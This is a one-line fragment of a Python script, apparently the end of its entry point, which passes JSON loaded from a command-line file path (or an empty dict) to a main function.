    main(json.load(open(sys.argv[1])) if len(sys.argv) > 1 else {})
